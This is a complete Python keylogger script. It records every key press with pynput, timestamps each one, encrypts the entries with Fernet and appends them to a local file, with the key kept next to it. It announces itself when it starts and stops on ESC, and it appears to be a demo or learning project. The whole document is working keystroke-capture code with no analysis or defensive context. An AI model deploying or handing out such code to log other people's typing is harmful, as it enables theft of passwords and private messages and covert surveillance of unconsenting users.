from pynput.keyboard import Listener
from datetime import datetime
from cryptography.fernet import Fernet
import os

# 🔐 Load or create encryption key
def load_or_create_key():
    if not os.path.exists("secret.key"):
        key = Fernet.generate_key()
        with open("secret.key", "wb") as f:
            f.write(key)
    return open("secret.key", "rb").read()

key = load_or_create_key()
cipher = Fernet(key)

# 🔒 Encrypt data
def encrypt_data(data):
    return cipher.encrypt(data.encode())

# 📝 Write encrypted data to file
def write_to_file(text):
    encrypted = encrypt_data(text)
    with open("logs.enc", "ab") as f:
        f.write(encrypted + b"\n")

# ⌨️ Capture key press
def on_press(key):
    time = datetime.now().strftime("%H:%M:%S")
    key = str(key).replace("'", "")

    if key == "Key.space":
        key = " "
    elif key == "Key.enter":
        key = "\n"

    data = f"[{time}] {key}"
    write_to_file(data)

# 🛑 Stop when ESC is pressed
def on_release(key):
    if key == "Key.esc":
        return False

# ▶️ Main execution with safe stop
print("🔴 Keylogger Started (Press ESC to stop)")

try:
    with Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()
except KeyboardInterrupt:
    print("\n🛑 Keylogger stopped safely (Ctrl+C)")